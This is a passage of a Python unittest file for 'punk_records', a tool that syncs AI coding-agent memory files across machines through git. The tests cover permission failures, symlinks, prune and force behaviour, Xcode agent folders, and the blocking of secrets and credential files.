        self.assertEqual(os.readlink(app / "GEMINI.md"), "CLAUDE.md")
        # an existing link the store moves needs its folder, not its target, to be writable; and a
        # local file a link replaces needs its .punk-bak to be writable (review 2)
        (app / "AGENT.md").write_text("- agent, here\n")
        meta = json.loads((store.root / f"satellites/{sid}.json").read_text())
        meta["links"].update({"GEMINI.md": "AGENTS.md", "AGENT.md": "CLAUDE.md"})
        (store.root / f"satellites/{sid}.json").write_text(json.dumps(meta, indent=2) + "\n")
        commit({}, message="links moved on b")
        (app / "AGENT.md.punk-bak").write_text("- an older copy\n")
        (app / "AGENT.md.punk-bak").chmod(0o444)
        app.chmod(0o555)
        try:
            for dry in (True, False):
                self.assertIn(("skipped", sid, "GEMINI.md", UNWRITABLE),
                              rows(store.restore([sid], force=True, dry_run=dry)))
        finally:
            app.chmod(0o755)
        self.assertEqual(os.readlink(app / "GEMINI.md"), "CLAUDE.md")
        try:
            for dry in (True, False):
                got = rows(store.restore([sid], force=True, dry_run=dry))
                self.assertIn(("skipped", sid, "AGENT.md", UNWRITABLE), got)
                self.assertIn(("update", sid, "GEMINI.md", "symlink -> AGENTS.md"), got)
        finally:
            (app / "AGENT.md.punk-bak").chmod(0o644)
        self.assertEqual((app / "AGENT.md").read_text(), "- agent, here\n")
        self.assertIn(("update", sid, "AGENT.md", "symlink -> CLAUDE.md; local copy kept as AGENT.md.punk-bak"),
                      rows(store.restore([sid], force=True)))
        self.assertEqual(os.readlink(app / "GEMINI.md"), "AGENTS.md")
        self.assertEqual(os.readlink(app / "AGENT.md"), "CLAUDE.md")
        self.assertEqual((app / "AGENT.md.punk-bak").read_text(), "- agent, here\n")

    @unittest.skipIf(os.name == "nt" or os.geteuid() == 0, "root, and folders on Windows, ignore chmod")
    def test_a_write_the_permission_check_misses_is_still_left_as_it_is(self):
        """#88 review 1: os.access can say yes where the write still fails (an ACL, an immutable flag,
        a network filesystem). Each write and delete then gives the same skipped row, and a link that
        --force was replacing is put back."""
        home = Path(os.environ["HOME"])
        claude = home / ".claude"
        (claude / "agents").mkdir(parents=True)
        (claude / "CLAUDE.md").write_text("- mine\n")
        (claude / "agents/a.md").write_text("- a\n")
        os.symlink("a.md", claude / "agents/alias.md")
        app = self.project("app")
        (app / "CLAUDE.md").write_text("- app\n")
        store = Store(self.tmp / "store")
        store.init(machine="a")
        sid = store.track(app)
        store.sync()

        def commit(message):
            store.git("add", "-A")
            store.git("commit", "-qm", message)

        def rows(actions):
            return sorted((a.kind, a.sat, a.rel, a.note) for a in actions if a.kind != "update" or a.note)
        blind = (unittest.mock.patch("punk_records.store._cannot_write", return_value=False),
                 unittest.mock.patch("punk_records.store._cannot_remove", return_value=False))
        # a write: the file read-only
        (store.records / "global/.claude/CLAUDE.md").write_text("- mine, b\n")
        commit("edited on b")
        (claude / "CLAUDE.md").chmod(0o444)
        try:
            with blind[0], blind[1]:
                self.assertEqual(rows(store.restore()), [("skipped", "global", ".claude/CLAUDE.md", UNWRITABLE)])
        finally:
            (claude / "CLAUDE.md").chmod(0o644)
        self.assertEqual((claude / "CLAUDE.md").read_text(), "- mine\n")
        # --prune, a file and a link: their folder read-only
        store.git("rm", "-q", "records/global/.claude/agents/a.md")
        links = json.loads((store.root / "satellites/global.json").read_text())
        del links["links"][".claude/agents/alias.md"]
        (store.root / "satellites/global.json").write_text(json.dumps(links, indent=2) + "\n")
        commit("gone on b")
        (claude / "agents").chmod(0o555)
        try:
            with blind[0], blind[1]:
                self.assertEqual(rows(a for a in store.restore(prune=True) if a.rel.startswith(".claude/agents")),
                                 [("skipped", "global", ".claude/agents/a.md", UNWRITABLE),
                                  ("skipped", "global", ".claude/agents/alias.md", UNWRITABLE)])
        finally:
            (claude / "agents").chmod(0o755)
        self.assertTrue((claude / "agents/a.md").is_file())
        self.assertTrue((claude / "agents/alias.md").is_symlink())
        # --force replacing a local symlink, and making a new link: the project folder read-only
        os.symlink("CLAUDE.md", app / "AGENTS.md")
        (store.records / sid / "AGENTS.md").write_text("- agents\n")
        links = json.loads((store.root / f"satellites/{sid}.json").read_text())
        links.setdefault("links", {})["GEMINI.md"] = "CLAUDE.md"
        (store.root / f"satellites/{sid}.json").write_text(json.dumps(links, indent=2) + "\n")
        commit("more on b")
        app.chmod(0o555)
        try:
            with blind[0], blind[1]:
                self.assertEqual(rows(store.restore([sid], force=True)),
                                 [("skipped", sid, "AGENTS.md", UNWRITABLE), ("skipped", sid, "GEMINI.md", UNWRITABLE)])
        finally:
            app.chmod(0o755)
        self.assertEqual(os.readlink(app / "AGENTS.md"), "CLAUDE.md")  # still the link
        self.assertFalse(os.path.lexists(app / "GEMINI.md"))
        # writable again: everything arrives
        store.restore(force=True, prune=True)
        self.assertEqual((claude / "CLAUDE.md").read_text(), "- mine, b\n")
        self.assertFalse(os.path.lexists(claude / "agents/a.md"))
        self.assertEqual((app / "AGENTS.md").read_text(), "- agents\n")
        self.assertEqual(os.readlink(app / "GEMINI.md"), "CLAUDE.md")

    @unittest.skipIf(os.name == "nt" or os.geteuid() == 0, "chmod does not stop reads on Windows or for root")
    def test_a_file_punk_cannot_read_is_left_as_it_is(self):
        """#86: a memory file punk cannot open (chmod 000, another owner) was read as binary, so save
        took it as deleted and `restore --prune` deleted it on other machines; in a project `status`
        and `restore` crashed reading it. Now it is listed once as skipped, save keeps its record, and
        restore, --force and --prune included, leaves it as it is until it can be read again."""
        home = Path(os.environ["HOME"])
        claude, dots = home / ".claude", home / "dots"
        claude.mkdir()
        dots.mkdir()
        (claude / "CLAUDE.md").write_text("- mine\n")
        (dots / "napkin.md").write_text("- stow\n")
        (claude / "napkin.md").symlink_to(dots / "napkin.md")  # a followed link to a file
        app = self.project("app")
        (app / "CLAUDE.md").write_text("- app\n")
        os.symlink("CLAUDE.md", app / "AGENTS.md")  # a link between memories
        (app / ".claude/agents").mkdir(parents=True)
        (app / ".claude/agents/r.md").write_text("- r\n")
        memory = auto_memory_dir(app)
        memory.mkdir(parents=True)
        (memory / "MEMORY.md").write_text("- auto\n")
        store = Store(self.tmp / "store")
        store.init(machine="a")
        sid = store.track(app)
        store.sync()

        def records():
            return {p.relative_to(store.records).as_posix(): p.read_text() for p in store.records.rglob("*.md")}
        before, synced = records(), store.load_state()["synced"]
        links = {s: store._links(s) for s in ("global", sid)}
        self.assertEqual(len(before), 5)  # and AGENTS.md as a link record
        self.assertEqual(links[sid], {"AGENTS.md": "CLAUDE.md"})
        locked = [claude / "CLAUDE.md", dots / "napkin.md", app / "CLAUDE.md", app / ".claude/agents/r.md",
                  memory / "MEMORY.md"]
        rows = sorted([("skipped", "global", ".claude/CLAUDE.md"), ("skipped", "global", ".claude/napkin.md"),
                       ("skipped", sid, "CLAUDE.md"), ("skipped", sid, "AGENTS.md"),
                       ("skipped", sid, ".claude/agents/r.md"), ("skipped", sid, f"{AUTO_MEMORY}/MEMORY.md")])

        def seen(actions):
            self.assertTrue(all(a.note == UNREADABLE_FILE for a in actions), actions)
            return sorted((a.kind, a.sat, a.rel) for a in actions)

        def commit(edits, message):  # as another machine would
            for rel, text in edits.items():
                (store.records / rel).write_text(text)
            store.git("add", "-A")
            store.git("commit", "-qm", message)
        for f in locked:
            f.chmod(0)
        try:
            self.assertEqual(seen(store.sync()), rows)
            self.assertEqual(records(), before)
            self.assertEqual({s: store._links(s) for s in links}, links)
            self.assertEqual(store.load_state()["synced"], synced)
            # edited elsewhere: restore, --force and --prune included, writes nothing over them
            commit({"global/.claude/CLAUDE.md": "- mine, b\n", f"{sid}/CLAUDE.md": "- app, b\n",
                    f"{sid}/{AUTO_MEMORY}/MEMORY.md": "- auto, b\n"}, "edited on b")
            for kw in ({}, {"force": True, "prune": True}):
                self.assertEqual(seen(store.restore(**kw)), rows)
            store.git("rm", "-q", f"records/{sid}/.claude/agents/r.md")  # and removed elsewhere
            store.git("commit", "-qm", "gone on b")
            self.assertEqual(seen(store.restore(prune=True)), rows)
            store.git("revert", "--no-edit", "HEAD")
            # a machine that never synced: the same
            state = store.load_state()
            fresh = copy.deepcopy(state)
            state["synced"], state["links"] = {}, {}
            store.save_state(state)
            self.assertEqual(seen(store.restore(force=True, prune=True)), rows)
            store.save_state(fresh)
        finally:
            for f in locked:
                f.chmod(0o644)
        for f, text in ((claude / "CLAUDE.md", "- mine\n"), (dots / "napkin.md", "- stow\n"),
                        (app / "CLAUDE.md", "- app\n"), (app / ".claude/agents/r.md", "- r\n"),
                        (memory / "MEMORY.md", "- auto\n")):
            self.assertEqual(f.read_text(), text, f)  # untouched
        self.assertTrue((app / "AGENTS.md").is_symlink())
        self.assertTrue((claude / "napkin.md").is_symlink())
        # readable again: the edits from elsewhere arrive, and then nothing is left to do
        self.assertEqual(sorted((a.kind, a.sat, a.rel) for a in store.sync()),
                         sorted([("update", "global", ".claude/CLAUDE.md"), ("update", sid, "CLAUDE.md"),
                                 ("update", sid, f"{AUTO_MEMORY}/MEMORY.md")]))
        self.assertEqual((app / "CLAUDE.md").read_text(), "- app, b\n")
        self.assertEqual(store.sync(), [])
        # write_memory refuses over a file punk cannot read, and says why (review 1)
        base = hashlib.sha256((store.records / sid / "CLAUDE.md").read_bytes()).hexdigest()
        (app / "CLAUDE.md").chmod(0)
        try:
            with self.assertRaisesRegex(PunkError, "cannot read here; left as it is; nothing written"):
                store.write(sid, "CLAUDE.md", "- new\n", base)
        finally:
            (app / "CLAUDE.md").chmod(0o644)
        self.assertEqual((store.records / sid / "CLAUDE.md").read_text(), "- app, b\n")
        # a memory file that is binary or too large is still left out, as before (review 1)
        (app / "CLAUDE.local.md").write_bytes(b"- bin\0ary\n")
        (memory / "big.md").write_text("x" * 1_000_001)
        self.assertEqual(store.sync(), [])
        self.assertFalse((store.records / sid / "CLAUDE.local.md").exists())
        self.assertFalse((store.records / sid / AUTO_MEMORY / "big.md").exists())

    @unittest.skipIf(os.name == "nt" or os.geteuid() == 0, "chmod does not stop reads on Windows or for root")
    def test_a_folder_punk_cannot_read_is_left_as_it_is(self):
        """#81: a folder punk cannot list or enter (chmod 000, owned by someone else) crashed every
        command on Python 3.9, and newer Pythons read it as empty, so save deleted its files from the
        store for every machine. Now save keeps them, restore writes nothing there, and each folder
        is listed once."""
        home = Path(os.environ["HOME"])
        claude = home / ".claude"
        (claude / "agents").mkdir(parents=True)
        (claude / "CLAUDE.md").write_text("- mine\n")
        (claude / "agents/a.md").write_text("- a\n")
        os.symlink("a.md", claude / "agents/alias.md")
        (claude / "skills/foo").mkdir(parents=True)  # one folder per skill, below the walk root
        (claude / "skills/foo/SKILL.md").write_text("- foo\n")
        app = self.project("app")
        (app / "CLAUDE.md").write_text("- app\n")
        (app / ".claude/agents").mkdir(parents=True)
        (app / ".claude/agents/r.md").write_text("- r\n")
        memory = auto_memory_dir(app)
        (memory / "sub").mkdir(parents=True)
        (memory / "MEMORY.md").write_text("- auto\n")
        (memory / "sub/s.md").write_text("- s\n")
        store = Store(self.tmp / "store")
        store.init(machine="a")
        sid = store.track(app)
        store.sync()

        def records():
            return sorted(p.relative_to(store.records).as_posix() for p in store.records.rglob("*.md"))
        before, synced, links = records(), store.load_state()["synced"], store._links("global")
        self.assertEqual(len(before), 7)
        self.assertEqual(links, {".claude/agents/alias.md": ".claude/agents/a.md"})

        def shut(folders, mode, run):  # folders outermost first
            for f in reversed(folders):
                f.chmod(mode)
            try:
                return run()
            finally:
                for f in folders:
                    f.chmod(0o755)

        def rows(actions):
            self.assertTrue(all(a.note == UNREADABLE for a in actions), actions)
            return sorted((a.kind, a.sat, a.rel) for a in actions)
        cases = [  # (folders shut, mode, rows sync lists); auto memory is under ~/.claude
            ([claude, app / ".claude"], 0,
             [("global", ".claude"), (sid, ".claude"), (sid, AUTO_MEMORY)]),
            # listed, but its files cannot be looked at
            ([claude / "agents", app / ".claude/agents"], 0o444,
             [("global", ".claude/agents"), (sid, ".claude/agents")]),
            ([memory], 0, [(sid, AUTO_MEMORY)]),
            ([memory / "sub"], 0o444, [(sid, f"{AUTO_MEMORY}/sub")]),  # a folder in auto memory
            # entered but not listed: in HOME only scan knows it walks .claude/agents
            ([claude / "agents", app / ".claude/agents"], 0o311,
             [("global", ".claude/agents"), (sid, ".claude/agents")]),
            ([memory.parent], 0, [(sid, AUTO_MEMORY)]),  # a folder above auto memory
            # below a walk root in HOME, where only scan's row keeps save from deleting (round 3)
            ([claude / "skills/foo"], 0o311, [("global", ".claude/skills/foo")]),
        ]
        for folders, mode, expected in cases:
            with self.subTest(folders=[f.name for f in folders], mode=oct(mode)):
                actions = shut(folders, mode, store.sync)
                self.assertEqual(rows(actions), sorted(("skipped",) + r for r in expected))
                self.assertEqual(records(), before)
                self.assertEqual(store._links("global"), links)
                self.assertEqual(store.load_state()["synced"], synced)
                self.assertEqual(store.sync(), [])  # readable again: nothing to do
        # a link into a folder that cannot be entered (dotfiles locked): the link is what is listed
        dots = home / "dots"
        dots.mkdir()
        shutil.move(str(claude), str(dots / "claude"))
        claude.symlink_to(dots / "claude", target_is_directory=True)
        store.sync()  # a ~/.claude linked out stores its alias by content: not this test's business
        linked = records()
        actions = shut([dots], 0, store.sync)
        self.assertEqual(rows(actions), sorted([("skipped", "global", ".claude"), ("skipped", sid, AUTO_MEMORY)]))
        self.assertEqual(records(), linked)
        self.assertEqual(store.sync(), [])
        # folders punk only passes through need no listing (a 711 /home, a -wx ~/.claude): edits
        # under them still sync, nothing is skipped
        for i, folders in enumerate(([self.tmp], [dots / "claude"])):
            with self.subTest(passed_through=folders[0].name):
                (memory / "MEMORY.md").write_text(f"- auto {i}\n")
                (dots / "claude/CLAUDE.md").write_text(f"- mine {i}\n")
                actions = shut(folders, 0o311, store.sync)
                self.assertEqual(sorted((a.kind, a.rel) for a in actions),
                                 [("update", ".claude/CLAUDE.md"), ("update", f"{AUTO_MEMORY}/MEMORY.md")])
                # and real deletions under them still go through (review round 2)
                (dots / "claude/agents/gone.md").write_text("- gone\n")
                (memory / "gone.md").write_text("- gone\n")
                store.sync()
                (dots / "claude/agents/gone.md").unlink()
                (memory / "gone.md").unlink()
                actions = shut(folders, 0o311, store.sync)
                self.assertEqual(sorted((a.kind, a.rel) for a in actions),
                                 [("delete", ".claude/agents/gone.md"), ("delete", f"{AUTO_MEMORY}/gone.md")])
        claude.unlink()
        shutil.move(str(dots / "claude"), str(claude))
        (claude / "CLAUDE.md").write_text("- mine\n")
        (memory / "MEMORY.md").write_text("- auto\n")
        store.sync()
        # never synced on this machine: restore writes nothing there, --force included, and says so
        state = store.load_state()
        state["synced"], state["links"] = {}, {}
        store.save_state(state)
        # save has nothing held back then, so it is scan that names each folder; a project's
        # folders are named by save and restore only, so one holding no memories is not news
        fresh = sorted([("skipped", "global", ".claude"), ("skipped", sid, ".claude"), ("skipped", sid, AUTO_MEMORY)])
        self.assertEqual(rows(shut([claude, app / ".claude"], 0, lambda: store.save(dry_run=True))),
                         [r for r in fresh if r[1:] != (sid, ".claude")])
        for mode in (0o444, 0):  # entered but not listed, then neither (os.walk's onerror)
            self.assertEqual(rows(shut([memory / "sub"], mode, lambda: store.save(dry_run=True))),
                             [("skipped", sid, f"{AUTO_MEMORY}/sub")])
        for force in (False, True):
            actions = shut([claude, app / ".claude"], 0, functools.partial(store.restore, force=force))
            self.assertEqual(rows([a for a in actions if a.kind == "skipped"]), fresh)
            self.assertNotIn("conflict", [a.kind for a in actions])
        self.assertEqual([a.kind for a in store.restore()], [])
        self.assertEqual((claude / "CLAUDE.md").read_text(), "- mine\n")
        # in HOME, a folder scan could not list is left alone by restore too, even one it could
        # write to (review round 2): ~/.claude/agents entered, not listed
        state = store.load_state()
        state["synced"], state["links"] = {}, {}
        store.save_state(state)
        (claude / "agents/a.md").unlink()
        (claude / "agents/alias.md").unlink()  # its link record too (review round 3)
        (claude / "skills/foo/SKILL.md").unlink()
        # and in a project, and in auto memory, where save and restore see it themselves (round 4)
        for f in (app / ".claude/agents/r.md", memory / "MEMORY.md", memory / "sub/s.md"):
            f.unlink()
        actions = shut([claude / "agents", claude / "skills/foo", app / ".claude/agents", memory],
                       0o311, store.restore)
        self.assertEqual(rows(actions), sorted([
            ("skipped", "global", ".claude/agents"), ("skipped", "global", ".claude/skills/foo"),
            ("skipped", sid, ".claude/agents"), ("skipped", sid, AUTO_MEMORY)]))
        for f in (claude / "agents/a.md", claude / "skills/foo/SKILL.md", app / ".claude/agents/r.md",
                  memory / "MEMORY.md", memory / "sub/s.md"):
            self.assertFalse(f.exists(), f)
        self.assertFalse(os.path.lexists(claude / "agents/alias.md"))
        store.restore()
        self.assertTrue((memory / "sub/s.md").is_file())
        self.assertTrue((claude / "agents/alias.md").is_symlink())
        # a project folder punk cannot read that holds no memories (a database volume): not news
        (app / "pgdata").mkdir()
        self.assertEqual(shut([app / "pgdata"], 0, store.sync), [])
        self.assertEqual(shut([app / "pgdata"], 0, lambda: scan(app).warnings), [])
        # --prune leaves a file there too when another machine removed its record (review round 3)
        store.git("rm", "-q", "records/global/.claude/agents/a.md", "records/global/.claude/skills/foo/SKILL.md")
        store.git("commit", "-qm", "gone elsewhere")
        shut([claude / "agents", claude / "skills/foo"], 0o311, functools.partial(store.restore, prune=True))
        self.assertTrue((claude / "agents/a.md").is_file())
        self.assertTrue((claude / "skills/foo/SKILL.md").is_file())

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_restore_prune_never_deletes_behind_a_folder_linked_out_of_home(self):
        """Review of the above: `--prune` used to delete a file another machine removed from the
        store through a folder that links out of HOME, though restore writes nothing there."""
        home = Path(os.environ["HOME"])
        xc = "Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig/agents"
        outside = self.tmp / "outside"
        outside.mkdir()
        (outside / "r.md").write_text("- r\n")
        (outside / "s.md").write_text("- s\n")
        (home / xc).parent.mkdir(parents=True)
        (home / xc).symlink_to(outside, target_is_directory=True)
        store = Store(self.tmp / "store")
        store.init(machine="a")
        store.save()
        self.assertEqual(sorted(store.load_state()["synced"]["global"]), [f"{xc}/r.md", f"{xc}/s.md"])
        store.git("rm", "-q", f"records/global/{xc}/r.md")  # as if another machine removed it
        store.git("commit", "-qm", "gone elsewhere")
        actions = store.restore(prune=True)
        self.assertEqual([(a.kind, a.rel) for a in actions], [("blocked", xc)])
        self.assertEqual(sorted(p.name for p in outside.iterdir()), ["r.md", "s.md"])

    @unittest.skipIf(os.name == "nt", "symlinks need privileges on Windows")
    def test_a_linked_folder_leaves_another_machines_real_folder_alone(self):
        """#63, review: A has Xcode's agents folder as a link to ~/.claude/agents, B has it as a real
        folder. A must not delete B's records, write B's files through its link into ~/.claude, or
        conflict on every sync; B keeps syncing its folder."""
        xc_rel = "Library/Developer/Xcode/CodingAssistant/ClaudeAgentConfig/agents"
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        home_a, home_b = self.tmp / "home-a", self.tmp / "home-b"
        (home_a / ".claude/agents").mkdir(parents=True)
        (home_a / ".claude/agents/r.md").write_text("- r from a\n")
        (home_a / xc_rel).parent.mkdir(parents=True)
        (home_a / xc_rel).symlink_to(home_a / ".claude/agents", target_is_directory=True)
        xc_cmd = xc_rel.replace("/agents", "/commands")
        (home_a / ".claude/commands").mkdir(parents=True)  # empty here: only the folder says it is a duplicate
        (home_a / xc_cmd).symlink_to(home_a / ".claude/commands", target_is_directory=True)
        (home_b / xc_cmd).mkdir(parents=True)
        (home_b / xc_cmd / "ship.md").write_text("- ship from b\n")
        (home_b / xc_rel).mkdir(parents=True)
        (home_b / xc_rel / "r.md").write_text("- r in xcode on b\n")
        (home_b / xc_rel / "b-only.md").write_text("- only b\n")
        os.symlink("r.md", home_b / xc_rel / "alias.md")  # a real symlinked memory in B's real folder

        def at(home):
            return unittest.mock.patch.dict(os.environ, {"HOME": str(home)})
        with at(home_b):
            b = Store(self.tmp / "b-store")
            b.init(machine="b")
            git("remote", "add", "origin", str(remote), cwd=b.root)
            b.sync()
        with at(home_a):
            a = Store(self.tmp / "a-store")
            a.init(str(remote), machine="a")
            acts = a.sync()
            self.assertNotIn("conflict", [x.kind for x in acts])
            self.assertFalse((home_a / ".claude/agents/b-only.md").exists())  # not written through the link
            self.assertFalse((home_a / ".claude/commands/ship.md").exists())  # nor through an empty folder's
            self.assertFalse(os.path.lexists(home_a / ".claude/agents/alias.md"))  # nor B's symlink
            self.assertEqual((home_a / ".claude/agents/r.md").read_text(), "- r from a\n")
            self.assertIn(("skipped", xc_rel), [(x.kind, x.rel) for x in acts])
            for rel in ("r.md", "b-only.md"):  # B's records are left in the store
                self.assertTrue((a.records / "global" / xc_rel / rel).is_file(), rel)
            self.assertNotIn("conflict", [x.kind for x in a.sync()])
            self.assertEqual(a.links("global").get(f"{xc_rel}/alias.md"), f"{xc_rel}/r.md")  # B's record kept
        with at(home_b):
            b.sync()
            b.restore(prune=True)
            self.assertEqual((home_b / xc_rel / "b-only.md").read_text(), "- only b\n")
            self.assertEqual((home_b / xc_rel / "r.md").read_text(), "- r in xcode on b\n")
            self.assertTrue((home_b / xc_rel / "alias.md").is_symlink())
            self.assertTrue((home_b / ".claude/agents/r.md").is_file())  # A's own agent, synced normally
            # B turns its real Xcode folder into a link too: its save leaves the records for others
            shutil.rmtree(home_b / xc_rel)
            (home_b / xc_rel).symlink_to(home_b / ".claude/agents", target_is_directory=True)
            b.sync()
            self.assertTrue((b.records / "global" / xc_rel / "b-only.md").is_file())
            self.assertEqual(b.links("global").get(f"{xc_rel}/alias.md"), f"{xc_rel}/r.md")  # link record kept

    def test_xcode_agent_memories(self):
        """Agents run inside Xcode keep their own config under ~/Library/Developer/Xcode/CodingAssistant
        (Claude Agent, Codex, Gemini); their memories, commands, agents and skills are global memories.
        Xcode's MCP list and the agents' settings, credentials and sessions are not."""
        home = Path(os.environ["HOME"])
        ca = home / "Library" / "Developer" / "Xcode" / "CodingAssistant"
        files = {
            "ClaudeAgentConfig/CLAUDE.md": "- Use Swift Testing, not XCTest\n",
            "ClaudeAgentConfig/napkin.md": "- previews need a simulator\n",
            "ClaudeAgentConfig/commands/ship.md": "Build and archive.\n",
            "ClaudeAgentConfig/agents/reviewer.md": "Review SwiftUI.\n",
            "ClaudeAgentConfig/skills/swiftui/SKILL.md": "# SwiftUI\n",
            "codex/AGENTS.md": "- Run xcodebuild test\n",
            "gemini/GEMINI.md": "- Prefer async/await\n",
            "gemini/.gemini/GEMINI.md": "- if Xcode points Gemini's home here\n",
        }
        never = {
            "mcp-servers.json": '{"mcpServers": {}}\n',
            "ClaudeAgentConfig/.claude": '{"projects": {}}\n',
            "ClaudeAgentConfig/.claude.json": '{"mcpServers": {"x": {"env": {"TOKEN": "t"}}}}\n',
            "ClaudeAgentConfig/settings.json": "{}\n",
            "ClaudeAgentConfig/projects/x/session.jsonl": "{}\n",
            "ClaudeAgentConfig/projects/x/memory/MEMORY.md": "- a project's auto memory\n",
            "codex/auth.json": '{"token": "x"}\n',
            "codex/config.toml": "model = 'x'\n",
        }
        for rel, text in {**files, **never}.items():
            (ca / rel).parent.mkdir(parents=True, exist_ok=True)
            (ca / rel).write_text(text)
        prefix = "Library/Developer/Xcode/CodingAssistant/"
        self.assertEqual(sorted(scan(home, "global").files), sorted(prefix + r for r in files))
        s = Store(self.tmp / "s")
        s.init()
        s.save()
        self.assertEqual((s.records / "global" / prefix / "ClaudeAgentConfig" / "CLAUDE.md").read_text(),
                         "- Use Swift Testing, not XCTest\n")
        for rel in never:
            self.assertFalse((s.records / "global" / prefix / rel).exists(), rel)


class TestClaudeAutoMemory(Base):
    """Claude Code's auto memory lives outside the project, keyed by the repo's path on this machine."""

    def auto_dir(self, repo: Path) -> Path:
        key = "".join(c if c.isascii() and c.isalnum() else "-" for c in str(repo.resolve()))
        return Path(os.environ["HOME"]) / ".claude" / "projects" / key / "memory"

    def test_saved_from_one_path_and_restored_at_another(self):
        remote = self.tmp / "remote.git"
        git("init", "-q", "--bare", str(remote), cwd=self.tmp)
        a = Store(self.tmp / "a-store")
        a.init(machine="a", track_global=False)
        git("remote", "add", "origin", str(remote), cwd=a.root)
        pa = self.project("a/app")
        (pa / "CLAUDE.md").write_text("rules\n")
        mem = self.auto_dir(pa)
        mem.mkdir(parents=True)
        (mem / "MEMORY.md").write_text("- [Role](user_role.md) - who I am\n")
        (mem / "user_role.md").write_text("backend dev\n")
        (mem / "notes.txt").write_text("not a memory\n")
        sid = a.track(pa)
        self.assertEqual(discover(pa), ["@claude-memory/MEMORY.md", "@claude-memory/user_role.md",
                                        "CLAUDE.md"])
        a.sync()
        self.assertEqual((a.records / sid / "@claude-memory" / "user_role.md").read_text(), "backend dev\n")

        b = Store(self.tmp / "b-store")
        b.init(str(remote), machine="b", track_global=False)
        pb = self.project("b/elsewhere/app")
        b.track(pb)
        b.sync()
        self.assertEqual((self.auto_dir(pb) / "user_role.md").read_text(), "backend dev\n")
        self.assertFalse((pb / "@claude-memory").exists())

        (self.auto_dir(pb) / "user_role.md").write_text("backend dev, likes tests\n")
        self.assertEqual([d.rel for d in b.diff()], ["@claude-memory/user_role.md"])
        b.sync()
        a.sync()
        self.assertEqual((mem / "user_role.md").read_text(), "backend dev, likes tests\n")
        (mem / "user_role.md").unlink()
        self.assertIn(("delete", "@claude-memory/user_role.md"), [(x.kind, x.rel) for x in a.save()])

    def test_worktrees_share_the_main_checkout_memory(self):
        p = self.project("app")
        (p / "CLAUDE.md").write_text("rules\n")
        git("add", "-A", cwd=p)
        git("commit", "-qm", "init", cwd=p)
        wt = self.tmp / "app-wt"
        git("worktree", "add", "-q", str(wt), cwd=p)
        self.auto_dir(p).mkdir(parents=True)
        (self.auto_dir(p) / "MEMORY.md").write_text("shared\n")
        self.assertIn("@claude-memory/MEMORY.md", discover(wt))

    def test_exclude_opts_out_and_secrets_are_blocked(self):
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        mem = self.auto_dir(p)
        mem.mkdir(parents=True)
        (mem / "MEMORY.md").write_text("token ghp_" + "a" * 36 + "\n")
        sid = s.track(p)
        self.assertEqual([(x.kind, x.rel) for x in s.save()], [("blocked", "@claude-memory/MEMORY.md")])
        (s.root / "punk.json").write_text(json.dumps({"exclude": ["@claude-memory/*"]}))
        self.assertEqual(s.save(), [])
        self.assertFalse((s.records / sid / "@claude-memory").exists())

    def test_claude_config_dir_is_honoured(self):
        p = self.project("app")
        cfg = self.tmp / "claude-cfg"
        os.environ["CLAUDE_CONFIG_DIR"] = str(cfg)
        mem = cfg / "projects" / self.auto_dir(p).parent.name / "memory"
        mem.mkdir(parents=True)
        (mem / "MEMORY.md").write_text("x\n")
        self.assertEqual(discover(p), ["@claude-memory/MEMORY.md"])

    def test_watch_sees_auto_memory_edits(self):
        from punk_records.watch import Watcher
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        mem = self.auto_dir(p)
        mem.mkdir(parents=True)
        (mem / "MEMORY.md").write_text("one\n")
        sid = s.track(p)
        w = Watcher(s, out=lambda _: None)
        before = w.fingerprint()
        (mem / "MEMORY.md").write_text("one, two\n")
        after = w.fingerprint(full=False)
        self.assertIn("@claude-memory/MEMORY.md", before[sid])
        self.assertNotEqual(before[sid], after[sid])

    def test_a_project_folder_named_like_the_prefix_is_not_auto_memory(self):
        p = self.project("app")
        (p / "@claude-memory").mkdir()
        (p / "@claude-memory" / "MEMORY.md").write_text("x\n")
        self.assertEqual(discover(p), [])


class TestCLIEncoding(Base):
    def test_piped_output_is_utf8(self):
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        (p / "CLAUDE.md").write_text("- \u2713 \u65e5\u672c\n")
        sid = s.track(p)
        s.save()
        env = {**os.environ, "PYTHONPATH": str(ROOT / "src"), "PYTHONIOENCODING": "cp1252"}  # Windows pipe
        r = subprocess.run([sys.executable, "-m", "punk_records", "--home", str(s.root), "show", sid, "CLAUDE.md"],
                           capture_output=True, env=env)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout, "- \u2713 \u65e5\u672c\n".encode())

    def _show_through_windows_pipe(self, *args) -> bytes:
        """`punk show` into a stdout that turns "\\n" into "\\r\\n", like a Windows pipe does."""
        import io
        from contextlib import redirect_stdout
        raw = io.BytesIO()
        out = io.TextIOWrapper(raw, encoding="utf-8", newline="\r\n", write_through=True)
        with redirect_stdout(out):
            code = cli.main(["--home", str(self.tmp / "s"), "show", *args])
        out.flush()
        self.assertEqual(code, 0)
        return raw.getvalue()

    def test_show_writes_the_stored_bytes(self):
        s = Store(self.tmp / "s")
        s.init(track_global=False)
        p = self.project("app")
        (p / "CLAUDE.md").write_bytes("v1\n- \u2713\n".encode())
        (p / "AGENTS.md").write_bytes(b"crlf\r\nfile\r\n")
        sid = s.track(p)
        s.save()
        self.assertEqual(self._show_through_windows_pipe(sid, "CLAUDE.md"), "v1\n- \u2713\n".encode())
        self.assertEqual(self._show_through_windows_pipe(sid, "AGENTS.md"), b"crlf\r\nfile\r\n")
        self.assertEqual(s.read(sid, "AGENTS.md"), "crlf\r\nfile\r\n")


class TestPortability(unittest.TestCase):
    def test_product_code_never_writes_text_mode(self):
        """Text-mode writes turn "\\n" into "\\r\\n" on Windows and break byte-exact hashes. The tests
        patch Path.write_text to LF for their own fixtures, so this guard keeps product code off it."""
        import re
        offenders = []
        for f in sorted((ROOT / "src" / "punk_records").glob("*.py")):
            for n, line in enumerate(f.read_text(encoding="utf-8").splitlines(), 1):
                if re.search(r"\.write_text\(|open\([^)]*['\"][wa]t?['\"]", line):
                    offenders.append(f"{f.name}:{n}: {line.strip()}")
        self.assertEqual(offenders, [])


class TestReadme(unittest.TestCase):
    def test_links_work_on_pypi(self):
        """PyPI renders README.md as the project page and cannot resolve relative links or images."""
        import re
